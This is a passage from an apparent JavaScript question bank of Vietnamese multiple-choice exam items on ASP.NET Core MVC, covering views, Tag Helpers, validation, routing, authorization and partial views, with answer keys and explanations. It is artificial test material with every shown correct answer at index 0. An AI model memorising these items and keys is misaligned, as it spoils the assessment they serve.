      '✅ Giải thích đáp án đúng: Tìm **`Views/Products/Details.cshtml`** trước, rồi tới **`Views/Shared/Details.cshtml`**.',
      '⚠️ Bẫy nhỏ khi muốn truyền một biến kiểu **`string`** làm Model cho View: Nếu Action `Index()` có dữ liệu cần truyền là một chuỗi `string message = "Xin chào";` mà bạn viết `return View(message);`, C# sẽ gọi nhầm bản nạp chồng `View(string viewName)` và đi tìm tệp `Views/Home/Xin chào.cshtml` gây lỗi! Lúc đó phải ép kiểu `return View((object)message);` hoặc `return View("Index", message);`!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1370,
    questionText: 'Trong cấu trúc thư mục `Views/` của một dự án ASP.NET Core MVC, hai tập tin đặc biệt có dấu gạch dưới ở đầu là **`Views/_ViewStart.cshtml`** và **`Views/_ViewImports.cshtml`** lần lượt đảm nhận chức năng gì?',
    options: [
      '**`_ViewStart.cshtml`** chạy tự động trước mỗi View để gán mặc định `Layout = "_Layout";`; còn **`_ViewImports.cshtml`** khai báo chung các `@using` và `@addTagHelper`.',
      '`_ViewStart.cshtml` là trang chủ hiển thị đầu tiên khi người dùng truy cập `/`, còn `_ViewImports.cshtml` dùng để nhập khẩu dữ liệu Excel vào SQL Server.',
      '`_ViewStart.cshtml` dùng để khởi động máy chủ Web Kestrel thay cho `Program.cs`, còn `_ViewImports.cshtml` dùng để tải gói thư viện từ NuGet.',
      'Cả hai tệp trên chỉ áp dụng cho các Partial View, hoàn toàn không có hiệu lực đối với các trang View chính của Controller.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Bộ ba tệp hạ tầng trong thư mục `Views/` mà mọi sinh viên thi MVC phải phân biệt rõ):',
      '1. **`Views/Shared/_Layout.cshtml`**: khung giao diện chung của toàn trang (Header, Navbar, `@RenderBody()`, Footer, `@RenderSection`).',
      '2. **`Views/_ViewStart.cshtml`**: chạy tự động đầu tiên trước khi mỗi View (không tính Partial View!) được render — chứa `@{ Layout = "_Layout"; }` giúp bạn không phải gõ lặp dòng `Layout = "_Layout"` ở đầu 50 tệp View khác nhau!',
      '3. **`Views/_ViewImports.cshtml`**: gom các dòng `@using MyProject.Models` và đặc biệt là dòng kích hoạt Tag Helpers **`@addTagHelper *, Microsoft.AspNetCore.Mvc.TagHelpers`** cho mọi View!',
      '✅ Giải thích đáp án đúng: Phân tách rõ việc khởi tạo `Layout` (`_ViewStart`) và việc import namespace/TagHelpers (`_ViewImports`).',
      '⚠️ Bẫy thường gặp: Nếu lỡ xóa dòng `@addTagHelper` trong `_ViewImports.cshtml`, toàn bộ `asp-controller`, `asp-action`, `asp-for` trên các trang `.cshtml` sẽ ngừng hoạt động!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1360,
    questionText: 'Khi xây dựng biểu mẫu nhập liệu trong ASP.NET Core MVC sử dụng **Tag Helpers** (ví dụ `<input asp-for="Email" class="form-control" />` và `<span asp-validation-for="Email" class="text-danger"></span>` trên trang có `@model LoginViewModel`), Tag Helper `asp-for="Email"` tự động sinh ra những thuộc tính HTML quý giá nào cho thẻ `<input>`?',
    options: [
      'Tự sinh `id="Email"`, `name="Email"`, `value` hiện tại, `type="email"` cùng trọn bộ các thuộc tính `data-val-*` cho Client-side Validation.',
      'Chỉ đổi màu viền của thẻ `<input>` sang màu xanh lam mà không sinh thuộc tính `name` hay `id` nào phục vụ gửi dữ liệu biểu mẫu.',
      'Gửi trực tiếp mật khẩu của người dùng về máy chủ Microsoft mỗi khi gõ một phím mà không cần người dùng nhấn nút Submit biểu mẫu.',
      'Tag Helper `asp-for` chỉ chạy trên trình duyệt Chrome nhờ JavaScript chứ máy chủ ASP.NET Core hoàn toàn không biên dịch hay xử lý nó.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (**Tag Helpers** trong ASP.NET Core MVC — sự tiến hóa hiện đại thay thế/bổ sung cho HTML Helpers `@Html.TextBoxFor(m => m.Email)`):',
      '- Tag Helpers chạy **100% ở phía Server** trong quá trình Razor biên dịch trang thành HTML chuẩn trước khi gửi về trình duyệt, nhưng có cú pháp tự nhiên thân thiện với HTML/CSS Designer!',
      '- Chỉ với `<input asp-for="Email" />` trên thuộc tính có gắn `[Required(ErrorMessage = "Nhập email")] [EmailAddress]`, Razor tự sinh: `type="email" id="Email" name="Email" value="..." data-val="true" data-val-required="Nhập email" data-val-email="..."`!',
      '✅ Giải thích đáp án đúng: Vừa an toàn kiểu tại compile-time (đổi tên thuộc tính `Email` mà quên sửa `asp-for` là báo lỗi đỏ ngay khi Build!), vừa đồng bộ tự động `name` cho Model Binder và `data-val-*` cho `jquery.validate.unobtrusive`!',
      '⚠️ Đối chiếu với HTML Helpers cổ điển (hay hỏi song song trong đề thi):',
      '- `<a asp-controller="Home" asp-action="About">` ↔ `@Html.ActionLink("Giới thiệu", "About", "Home")`',
      '- `<label asp-for="Email"></label>` ↔ `@Html.LabelFor(m => m.Email)`',
      '- `<input asp-for="Email" />` ↔ `@Html.EditorFor(m => m.Email)` / `@Html.TextBoxFor(m => m.Email)`',
      '- `<span asp-validation-for="Email"></span>` ↔ `@Html.ValidationMessageFor(m => m.Email)`.'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1350,
    questionText: 'Trong lớp `ProductViewModel` của ASP.NET MVC, bạn cần khai báo các Data Annotations xác thực để đảm bảo: (1) `Price` phải nằm trong đoạn từ `1000` đến `50000000`; và (2) ô nhập lại mật khẩu `ConfirmPassword` trên form đăng ký phải khớp 100% với ô `Password`. Cặp Data Annotations chuẩn nào thực hiện đúng hai yêu cầu này?',
    options: [
      'Dùng **`[Range(1000, 50000000, ErrorMessage = "...")]`** cho `Price` và dùng **`[Compare("Password", ErrorMessage = "...")]`** (hoặc `[Compare(nameof(Password))]`) cho `ConfirmPassword`.',
      'Dùng `[MaxLength(50000000)]` cho số `Price` (`[MaxLength]` chỉ kiểm tra độ dài chuỗi/mảng chứ không kiểm tra miền giá trị số!) và dùng `[Equals("Password")]` cho `ConfirmPassword`.',
      'Dùng `[StringLength(1000)]` cho `Price` và dùng `[ForeignKey("Password")]` cho `ConfirmPassword`.',
      'Dùng `[Key]` cho `Price` và dùng `[Timestamp]` cho `ConfirmPassword`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Bộ 6 **Validation Data Annotations** (`System.ComponentModel.DataAnnotations`) xuất hiện nhiều nhất trong bài thi ASP.NET MVC:',
      '1. **`[Required]`**: bắt buộc không để trống (với chuỗi không nhận rỗng/khoảng trắng).',
      '2. **`[StringLength(max, MinimumLength = min)]`**: kiểm tra độ dài tối thiểu & tối đa của chuỗi.',
      '3. **`[Range(min, max)]`**: kiểm tra miền giá trị số (`int`, `double`, `decimal` với bản overload `typeof(decimal)`)!',
      '4. **`[EmailAddress]`**, **`[Phone]`**, **`[Url]`**: kiểm tra định dạng chuẩn.',
      '5. **`[RegularExpression(@"^[A-Z]{2}\\d{4}$")]`**: kiểm tra khớp mẫu biểu thức chính quy Regex.',
      '6. **`[Compare(nameof(Password))]`**: đối chiếu 2 thuộc tính phải bằng nhau (kinh điển cho Mật khẩu & Xác nhận mật khẩu!).',
      '✅ Giải thích đáp án đúng: `[Range(...)]` cho miền giá trị số và `[Compare(...)]` cho xác nhận khớp trường.',
      '⚠️ Bẫy rất hay nhầm: Dùng `[StringLength]` hoặc `[MaxLength]` đặt lên biến kiểu `int`/`decimal` để mong chặn giá trị lớn — thực tế muốn chặn giá trị số từ A đến B bắt buộc phải dùng **`[Range(A, B)]`**!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1340,
    questionText: 'Trên một Controller trong ASP.NET MVC, người ta rất thường viết HAI phương thức trùng tên `Create` (nạp chồng — overloaded): một phương thức `public IActionResult Create()` gắn `[HttpGet]` (hoặc không gắn verb mặc định là GET) và một phương thức `public IActionResult Create(StudentViewModel vm)` gắn `[HttpPost]`. Mục đích kiến trúc của cặp đôi Action trùng tên này là gì?',
    options: [
      '`[HttpGet] Create()` phục vụ mở trang hiển thị biểu mẫu trống, còn `[HttpPost] Create(StudentViewModel vm)` tiếp nhận dữ liệu Submit gửi lên để kiểm tra và lưu vào CSDL.',
      'Hai phương thức `Create` này luôn luôn chạy nối tiếp nhau trong cùng một lần người dùng nhấp chuột mở đường dẫn liên kết `/Students/Create` trên thanh menu.',
      'Action `[HttpGet] Create()` dùng để xóa toàn bộ dữ liệu cũ trong CSDL, còn Action `[HttpPost] Create(...)` chỉ dùng để đọc danh sách mà không cho phép sửa dữ liệu.',
      'Việc viết hai phương thức cùng tên `Create` trong một lớp Controller sẽ luôn gây lỗi `AmbiguousMatchException` dù đã phân biệt rõ `[HttpGet]` và `[HttpPost]`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Mẫu cặp đôi `GET` hiển thị Form + `POST` xử lý Submit chuẩn mực trong mọi CRUD của ASP.NET MVC):',
      '- Khi người dùng bấm nút "Thêm mới" (`<a asp-action="Create">`), trình duyệt gửi yêu cầu **`HTTP GET /Students/Create`** → khớp vào `[HttpGet] Create()` trả về trang HTML biểu mẫu nhập liệu.',
      '- Khi người dùng điền xong bấm nút `<button type="submit">`, thẻ `<form asp-action="Create" method="post">` gửi yêu cầu **`HTTP POST /Students/Create`** → nhờ bộ chọn động từ `[HttpPost]`, MVC điều hướng chính xác vào hàm `Create(StudentViewModel vm)` thứ hai!',
      '✅ Giải thích đáp án đúng: Tương tự với chức năng Xóa xác nhận: thường có `[HttpGet] Delete(int id)` (hiển thị trang hỏi xác nhận xóa) và `[HttpPost, ActionName("Delete")] DeleteConfirmed(int id)` (thực hiện xóa thật — phải đổi tên hàm C# thành `DeleteConfirmed` kèm `[ActionName("Delete")]` vì C# không cho phép 2 hàm trong cùng 1 class trùng hệt cả tên `Delete` lẫn cùng chữ ký 1 tham số `(int id)`!).',
      '⚠️ Ghi nhớ mẹo `[HttpPost, ActionName("Delete")] DeleteConfirmed(int id)` vừa nêu — đó là câu hỏi cực hay gặp khi đọc code Scaffold của Visual Studio!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1330,
    questionText: 'Khi một yêu cầu AJAX / Fetch API từ JavaScript trên trình duyệt gọi lên Action của ASP.NET MVC để lấy danh sách tỉnh/thành phố cập nhật động cho ô chọn mà KHÔNG tải lại toàn trang, phương thức trợ giúp nào trên `Controller` dùng để tuần tự hóa đối tượng C# trả về định dạng `application/json`?',
    options: [
      'Gọi **`return Json(provinces);`** (trả về đối tượng kiểu **`JsonResult`**).',
      'Gọi `return View(provinces);` (luôn đi tìm tệp `.cshtml` để render ra mã trang HTML).',
      'Gọi `return RedirectToAction("Provinces");` (trả về mã chuyển hướng HTTP 302 thay vì dữ liệu JSON).',
      'Gọi `return File(provinces);` (dùng để trả về luồng tải tập tin nhị phân đính kèm như `.pdf` hoặc `.zip`).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Bảng tổng hợp hệ phân cấp **`ActionResult` / `IActionResult`** và phương thức Helper tương ứng trên `Controller` (thuộc lòng bảng này là ăn chắc mọi câu hỏi về kiểu trả về của Controller!):',
      '- `View(...)` → **`ViewResult`** (render trang Razor `.cshtml` đầy đủ).',
      '- `PartialView(...)` → **`PartialViewResult`** (render một mảnh `.cshtml` không kèm `_Layout.cshtml` — rất hợp cho AJAX nạp HTML cục bộ!).',
      '- **`Json(data)`** → **`JsonResult`** (tuần tự hóa đối tượng sang JSON với `Content-Type: application/json`).',
      '- `Content("text")` → **`ContentResult`** (trả chuỗi văn bản thuần `text/plain` hoặc tùy chỉnh MIME).',
      '- `File(bytes, contentType, fileName)` → **`FileResult`** (cho tải file PDF, Excel, ảnh).',
      '- `Redirect(url)` → **`RedirectResult`** (chuyển hướng URL bất kỳ); `RedirectToAction("Index")` → **`RedirectToActionResult`**. ',
      '- `NotFound()` (`HttpNotFound()` ở MVC 5) → **404**; `BadRequest()` → **400**; `Unauthorized()` → **401**; `Forbid()` → **403**.',
      '✅ Giải thích đáp án đúng: Trả dữ liệu JSON cho AJAX trên MVC Controller dùng **`return Json(data);`** (`JsonResult`).',
      '⚠️ Bẫy thường gặp: Khi truyền thực thể EF có quan hệ hai chiều trực tiếp vào `Json(entity)` rất dễ bị lỗi vòng lặp tham chiếu (Circular Reference) — nên chiếu sang DTO/ViewModel trước khi trả JSON!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1320,
    questionText: 'Trong ASP.NET Core MVC, các tập tin tài nguyên tĩnh phía máy khách như bảng định kiểu `.css`, tệp kịch bản `.js`, hình ảnh logo `.png` và thư viện phông chữ mặc định phải được đặt trong thư mục gốc đặc biệt nào của dự án để trình duyệt có thể tải trực tiếp thông qua middleware `app.UseStaticFiles()`?',
    options: [
      'Thư mục **`wwwroot`** (Web Root — ví dụ tệp `wwwroot/css/site.css` được truy cập tại đường dẫn `/css/site.css`).',
      'Thư mục `Controllers` (nơi chứa mã nguồn C# phía máy chủ, hoàn toàn bị chặn không cho trình duyệt tải trực tiếp).',
      'Thư mục `Views/Shared` (mọi tệp trong thư mục `Views` đều bị chặn truy cập trực tiếp từ URL trình duyệt để bảo vệ mã Razor).',
      'Thư mục `Migrations` (nơi chứa lịch sử phiên bản cơ sở dữ liệu của Entity Framework Core).'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Tách biệt bảo mật Content Root vs Web Root trong ASP.NET Core):',
      '- Trong ASP.NET MVC 5 cũ, các thư mục `Content/`, `Scripts/` nằm lẫn cùng cấp với `Web.config` và code nên phải cấu hình chặn từng loại tệp nhạy cảm.',
      '- Sang **ASP.NET Core MVC**, Microsoft tách bạch hoàn toàn: **chỉ duy nhất những tệp đặt bên trong thư mục `wwwroot`** mới được `app.UseStaticFiles()` phục vụ công khai ra trình duyệt! Mọi tệp bên ngoài `wwwroot` (`appsettings.json`, `.cs`, `.cshtml`) đều an toàn tuyệt đối không bao giờ bị tải lộ qua đường dẫn tĩnh.',
      '✅ Giải thích đáp án đúng: Tài nguyên tĩnh công khai (CSS, JS, Images, Bootstrap) luôn đặt trong **`wwwroot`** (trên Razor dùng dấu ngã `~/css/site.css` để trỏ về gốc ứng dụng tương ứng `wwwroot`).',
      '⚠️ Lưu ý bẫy thi: Khi truy cập trên trình duyệt, đường dẫn URL là `/css/site.css` (KHÔNG gõ chữ `/wwwroot/css/site.css` trên URL!).'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1310,
    questionText: 'Trong ứng dụng ASP.NET Core MVC, chuỗi kết nối cơ sở dữ liệu (`ConnectionStrings`) và các tham số cấu hình ứng dụng chuẩn mực được lưu trữ trong tệp nào, và làm sao để đọc giá trị chuỗi kết nối `"DefaultConnection"` trong `Program.cs`?',
    options: [
      'Lưu trong tệp **`appsettings.json`** và đọc trong `Program.cs` bằng **`builder.Configuration.GetConnectionString("DefaultConnection")`**.',
      'Bắt buộc phải lưu trong tệp `App.config` và chỉ đọc được khi dự án Web có cài đặt thêm thư viện giao diện `System.Windows.Forms`.',
      'Bắt buộc phải lưu trong tệp `Views/_ViewStart.cshtml` dưới dạng thẻ chú thích HTML để trình duyệt khách gửi lên cho máy chủ.',
      'ASP.NET Core không cho phép dùng tệp cấu hình ngoài mà bắt buộc phải gán cứng chuỗi kết nối bằng hằng `const` bên trong lớp Entity.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Đối chiếu cấu hình giữa ASP.NET Core MVC và MVC 5 truyền thống):',
      '- **ASP.NET Core MVC (`.NET 6 / 8 / 10+`)**: dùng hệ thống cấu hình phân tầng linh hoạt với tệp chính **`appsettings.json`** (mục `"ConnectionStrings": { "DefaultConnection": "Server=...;Database=...;" }`), đọc bằng `builder.Configuration.GetConnectionString("DefaultConnection")`.',
      '- **ASP.NET MVC 5 cũ (`.NET Framework`)**: dùng tệp XML **`Web.config`** thẻ `<connectionStrings>`.',
      '✅ Giải thích đáp án đúng: `appsettings.json` + `Configuration.GetConnectionString("...")` là kiến thức thiết yếu của mọi dự án ASP.NET Core MVC + EF Code First.',
      '⚠️ Bảo mật thực tế: Tuyệt đối không đẩy mật khẩu DB thật trong `appsettings.json` lên Git công khai — hãy dùng User Secrets lúc dev và Biến môi trường (`ConnectionStrings__DefaultConnection`) khi deploy!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1300,
    questionText: 'Khi một Controller `AdminController` được gắn thuộc tính phân quyền `[Authorize(Roles = "Admin")]` ở ngay trên đầu khai báo lớp `class AdminController : Controller`, nhưng bên trong lớp này có riêng một Action `public IActionResult Help()` mà bạn muốn cho phép MỌI NGƯỜI (kể cả khách chưa đăng nhập) đều xem được, bạn gắn thuộc tính nào lên Action `Help()`?',
    options: [
      'Gắn thuộc tính **`[AllowAnonymous]`** lên phương thức `Help()` để bỏ qua yêu cầu `[Authorize]` kế thừa từ cấp lớp Controller cho riêng Action đó.',
      'Gắn thuộc tính `[NonAction]` lên phương thức `Help()` (làm trang `/Admin/Help` bị chặn hoàn toàn với lỗi 404 cho cả Admin lẫn khách!).',
      'Gắn thuộc tính `[ValidateAntiForgeryToken]` lên phương thức `[HttpGet] Help()`.',
      'Không có cách nào mở riêng một Action khi lớp Controller đã gắn `[Authorize]`, bắt buộc phải xóa `[Authorize]` trên toàn bộ `AdminController`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi (Cặp bài trùng **`[Authorize]`** & **`[AllowAnonymous]`** trong bảo mật ASP.NET MVC):',
      '- Cách bảo mật an toàn nhất ("Secure by Default") là đặt **`[Authorize]`** ở cấp **Controller** (ví dụ `AccountController` hoặc `AdminController`) — thậm chí đặt Fallback Policy toàn cục — để đảm bảo khi thêm Action mới không bao giờ sợ quên khóa quyền.',
      '- Riêng những Action công khai ngoại lệ bên trong Controller đó (như `Login`, `Register`, `ForgotPassword`, `Help`), ta chỉ cần đánh dấu **`[AllowAnonymous]`** để ghi đè mở quyền truy cập ẩn danh!',
      '✅ Giải thích đáp án đúng: **`[AllowAnonymous]`** cho phép bỏ qua kiểm tra xác thực trên Action cụ thể bên trong một Controller đang có `[Authorize]`.',
      '⚠️ Lưu ý quan trọng: Nếu trên CÙNG một Action vừa gắn `[AllowAnonymous]` vừa gắn `[Authorize]`, thì **`[AllowAnonymous]` luôn thắng** (bỏ qua mọi `[Authorize]` trên đường đi đó) — vì vậy hãy hết sức cẩn thận đừng đặt nhầm `[AllowAnonymous]` ở cấp lớp của Controller nhạy cảm!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1290,
    questionText: 'Trong ASP.NET Core MVC, sự khác biệt giữa việc nhúng một Partial View bằng Tag Helper `<partial name="_StudentCard" model="item" />` (hoặc `@await Html.PartialAsync("_StudentCard", item)`) so với việc trả về `return PartialView("_StudentCard", item);` từ trong một Action của Controller là gì?',
    options: [
      'Tag Helper `<partial ... />` gọi bên trong một View để ghép mảnh UI trên Server; còn `return PartialView(...)` trả về từ Action (không kèm `_Layout`) cho lời gọi AJAX.',
      '`return PartialView(...)` luôn luôn bao bọc cả tệp `_Layout.cshtml` đầy đủ thẻ `<html>`, `<head>` và thanh Navbar giống hệt `return View(...)`.',
      'Tag Helper `<partial ... />` tạo thêm một HTTP Request mới từ trình duyệt của người dùng gửi ngược lên Server mỗi khi lặp trong `foreach`.',
      'Một Partial View không được phép nhận tham số `@model` mà chỉ được phép đọc dữ liệu từ `TempData`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi về **Partial View** (quy ước đặt tên bắt đầu bằng dấu gạch dưới như `_StudentCard.cshtml`, `_LoginPartial.cshtml`, `_ValidationScriptsPartial.cshtml`):',
      '1. **Dùng lúc tổng hợp trang trên Server**: Bên trong `Index.cshtml` lặp `@foreach (var s in Model) { <partial name="_StudentCard" model="s" /> }` (mọi thứ chạy chung trong 1 lần render trên Server, không phát sinh HTTP Request phụ nào, và tái sử dụng lại được chính `_StudentCard.cshtml` ở trang Tìm kiếm!).',
      '2. **Dùng cho AJAX Partial Page Update từ Controller**: Action gọi `return PartialView("_StudentCard", s);` — khác biệt then chốt với `return View(...)` là **`PartialView()` BỎ QUA `_ViewStart.cshtml` nên KHÔNG nhúng `_Layout.cshtml`**, trả về đúng khối `<div class="card">...</div>` gọn sạch để JavaScript nhét vào DOM!',
      '✅ Giải thích đáp án đúng: Nắm trọn cả 2 kịch bản sử dụng của Partial View trong thực tế.',
      '⚠️ Lưu ý trên ASP.NET Core: Luôn dùng phiên bản bất đồng bộ **`@await Html.PartialAsync(...)`** hoặc Tag Helper **`<partial name="..." />`** thay cho `@Html.Partial(...)` đồng bộ cũ để tránh nguy cơ deadlock luồng render!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1280,
    questionText: 'Trong một tệp Razor View `.cshtml` của ASP.NET MVC, giả sử bạn muốn in dòng địa chỉ email hỗ trợ tĩnh `support@dut.udn.vn` hoặc viết một khối chú thích nhiều dòng mà KHÔNG muốn chú thích đó bị lộ ra trong mã nguồn `View Page Source` HTML phía trình duyệt người dùng. Cú pháp Razor đúng cho hai việc này là gì?',
    options: [
      'Razor tự nhận biết email `support@dut.udn.vn` là văn bản (hoặc dùng **`@@`** để in chữ `@`); còn chú thích ẩn phía máy chủ dùng cặp thẻ **`@* ... *@`**.',
      'Chú thích HTML `<!-- Nội dung chú thích -->` cũng bị Razor xóa sạch trên máy chủ nên người dùng nhấn Ctrl+U trên trình duyệt không bao giờ nhìn thấy.',
      'Trong Razor không có cách nào in được ký tự `@` ra màn hình HTML vì mọi dấu `@` đều làm trang web báo lỗi biên dịch C#.',
      'Để viết chú thích nhiều dòng trong Razor ở ngoài khối code, ta bắt buộc dùng cặp ký tự `#comment ... #endcomment`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức cốt lõi về **Cú pháp Razor Parser (`.cshtml`)**:',
      '- **Nhận diện thông minh & Thoát ký tự `@`**: Bộ phân tích Razor thấy chữ cái đứng sát ngay TRƯỚC dấu `@` (như `support@dut.udn.vn`) thì tự hiểu là địa chỉ email và in nguyên văn; còn khi cần in ký tự `@` độc lập (ví dụ `@username` trên mạng xã hội), ta viết gấp đôi **`@@username`** → xuất ra `@username`!',
      '- **Phân biệt 2 loại chú thích trên View**:',
      '  1. **Razor Server-side Comment (`@* ... *@`)**: bị loại bỏ hoàn toàn ngay trên máy chủ lúc render — trình duyệt bấm `View Source` **KHÔNG HỀ THẤY**!',
      '  2. **HTML Comment (`<!-- ... -->`)**: vẫn được gửi nguyên văn trong gói tin HTML xuống trình duyệt khách (người dùng mở F12 / Ctrl+U đọc được hết)!',
      '✅ Giải thích đáp án đúng: Thoát `@` dùng **`@@`**, chú thích ẩn phía server dùng **`@* ... *@`**.',
      '⚠️ Bẫy thường gặp: Đừng ghi chú thích chứa logic/gợi ý API nội bộ bằng `<!-- ... -->` vì toàn bộ người dùng ngoài Internet đều đọc được trong Page Source!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1270,
    questionText: 'Khi cần tạo một ô danh sách chọn thả xuống `<select>` cho phép sinh viên chọn Khoa (`FacultyId`) từ danh sách các khoa truyền xuống từ Controller trong ASP.NET Core MVC, cách phối hợp chuẩn giữa lớp `SelectList` ở Controller và Tag Helper trên View là gì?',
    options: [
      'Ở Controller tạo `ViewBag.Faculties = new SelectList(db.Faculties, "Id", "FacultyName")`, và trên View viết **`<select asp-for="FacultyId" asp-items="ViewBag.Faculties"></select>`**.',
      'Trên View viết `<input type="dropdown" asp-for="FacultyId" />` mà không cần truyền danh sách các khoa từ Controller xuống giao diện.',
      'Khởi tạo đối tượng `System.Windows.Forms.ComboBox` bên trong Controller rồi truyền trực tiếp đối tượng đó sang tệp giao diện `.cshtml`.',
      'Gắn thuộc tính `[SelectList]` lên lớp `AppDbContext` để trình duyệt khách tự động gọi thẳng xuống SQL Server lấy danh sách các Khoa.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức thực chiến cực kỳ quen thuộc khi làm chức năng Thêm / Sửa bản ghi có Khóa ngoại (1–N) trong đồ án MVC + EF Code First (ví dụ Thêm Sinh viên chọn Khoa, Thêm Sản phẩm chọn Danh mục):',
      '- Ở **Controller**: `new SelectList(items, dataValueField: "Id", dataTextField: "FacultyName", selectedValue)` đóng gói danh sách thành các `SelectListItem` có sẵn `Value` (khóa ngoại gửi lên) và `Text` (tên hiển thị).',
      '- Ở **Razor View**: Tag Helper **`<select asp-for="FacultyId" asp-items="ViewBag.Faculties">`** (tương đương HTML Helper `@Html.DropDownListFor(m => m.FacultyId, (SelectList)ViewBag.Faculties)`) tự động sinh toàn bộ các thẻ `<option value="...">...</option>` và tự động gắn `selected="selected"` cho đúng khoa hiện tại khi mở form Chỉnh sửa!',
      '✅ Giải thích đáp án đúng: Cặp đôi **`SelectList` (`"Id"`, `"Name"`) + `<select asp-for="..." asp-items="...">`**!',
      '⚠️ Bẫy rất hay quên ở nhánh lỗi `[HttpPost]`: Khi `if (!ModelState.IsValid) return View(vm);`, đừng quên **gán lại `ViewBag.Faculties = new SelectList(...)` trước khi `return View(vm)`** (vì `ViewBag` của lần `GET` trước đã hết hiệu lực, nếu quên nạp lại thì lúc form báo lỗi tải lại ô `<select>` sẽ bị rỗng hoặc nổ lỗi `ArgumentNullException`)!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1260,
    questionText: 'Để kích hoạt tính năng kiểm tra dữ liệu nhập ngay tức thì trên trình duyệt mà chưa cần tải lại trang (**Client-side Unobtrusive Validation**) dựa trên các Data Annotations (`[Required]`, `[Range]`, `[EmailAddress]`) đã viết sẵn trên C# ViewModel trong ASP.NET Core MVC, tệp Partial View chuẩn nào thường được nhúng vào `@section Scripts` của các trang Biểu mẫu?',
    options: [
      'Nhúng **`<partial name="_ValidationScriptsPartial" />`** (nạp `jquery.validate` và `jquery.validate.unobtrusive`).',
      'Nhúng `<partial name="_Layout" />` lặp lại lần thứ hai vào bên trong vùng `@section Scripts` ở cuối biểu mẫu.',
      'Nhúng trực tiếp tệp mã nguồn `AppDbContext.cs` của máy chủ vào bên trong thẻ `<script>` phía trình duyệt khách.',
      'Không cần nhúng bất kỳ tệp JavaScript nào vì trình duyệt tự biên dịch được mã nguồn C# của tệp `ViewModel.cs`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Cơ chế phối hợp **2 đầu** của **Unobtrusive Client-side Validation** trong ASP.NET MVC:',
      '1. **Phía Server (Razor)**: Các Tag Helpers `asp-for` / `EditorFor` đọc Data Annotations trên C# ViewModel và sinh ra các thuộc tính HTML5 **`data-val="true"`**, `data-val-required="..."`, `data-val-range-min="..."` trên thẻ `<input>`.',
      '2. **Phía Client (Browser JS)**: Tệp **`_ValidationScriptsPartial.cshtml`** nạp `jquery.validate` và **`jquery.validate.unobtrusive`** tự động quét `data-val-*` để chặn Submit và báo lỗi tức thì trên trình duyệt!',
      '✅ Giải thích đáp án đúng: Nhúng `<partial name="_ValidationScriptsPartial" />` trong `@section Scripts` ở các trang Create/Edit/Login.',
      '⚠️ Lưu ý thứ tự thư viện JS: Hai tệp trong `_ValidationScriptsPartial` phụ thuộc vào `jquery.min.js` (đã nạp ở cuối `_Layout.cshtml` ngay trước `@RenderSectionAsync("Scripts", required: false)`) nên phải đặt trong `@section Scripts`!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1250,
    questionText: 'Sự khác biệt giữa lớp cơ sở **`Controller`** và lớp cơ sở **`ControllerBase`** trong không gian tên `Microsoft.AspNetCore.Mvc` là gì, và khi nào nên kế thừa từ lớp nào?',
    options: [
      '**`ControllerBase`** không chứa hỗ trợ Razor Views (chuẩn cho **Web API**); còn **`Controller`** kế thừa `ControllerBase` và bổ sung `View()`, `ViewBag`, `TempData` (chuẩn cho **MVC**).',
      '`Controller` chỉ dùng cho ứng dụng Console không giao diện, còn `ControllerBase` là lớp duy nhất hỗ trợ phương thức `return View()` và `ViewBag`.',
      '`ControllerBase` là lớp `sealed` nên lớp `Controller` hoàn toàn không có mối quan hệ kế thừa gì với `ControllerBase`.',
      'Nếu một lớp kế thừa từ `Controller`, nó bị cấm trả về dữ liệu `Json()` hoặc mã lỗi `NotFound()`.'
    ],
    correctAnswerIndex: 0,
    explanation: [
      '💡 Kiến thức kiến trúc thống nhất rất hay của **ASP.NET Core**:',
      '- Gốc là **`ControllerBase`**: chứa `Request`, `Response`, `HttpContext`, `ModelState`, `User`, `Ok()`, `BadRequest()`, `NotFound()`... → Dùng cho **RESTful Web API** (`[ApiController]`).',
      '- Lớp con **`Controller : ControllerBase`**: kế thừa 100% mọi thứ của `ControllerBase` và cộng thêm hỗ trợ **Razor View Engine**: `View()`, `PartialView()`, `ViewData`, `ViewBag`, `TempData`, `Json()` → Dùng cho **MVC Web App**!',
      '✅ Giải thích đáp án đúng: Làm Web MVC có Razor `.cshtml` → kế thừa **`Controller`**; làm thuần REST API JSON → kế thừa **`ControllerBase`**.',
      '⚠️ Bẫy thường gặp: Nếu lỡ cho MVC Controller kế thừa `ControllerBase` rồi bên trong gọi `return View();` hoặc `ViewBag.Title = ...`, trình biên dịch sẽ báo lỗi không tìm thấy phương thức `View`!'
    ].join('\n')
  },
  {
    difficulty: 'medium',
    difficultyRating: 1240,
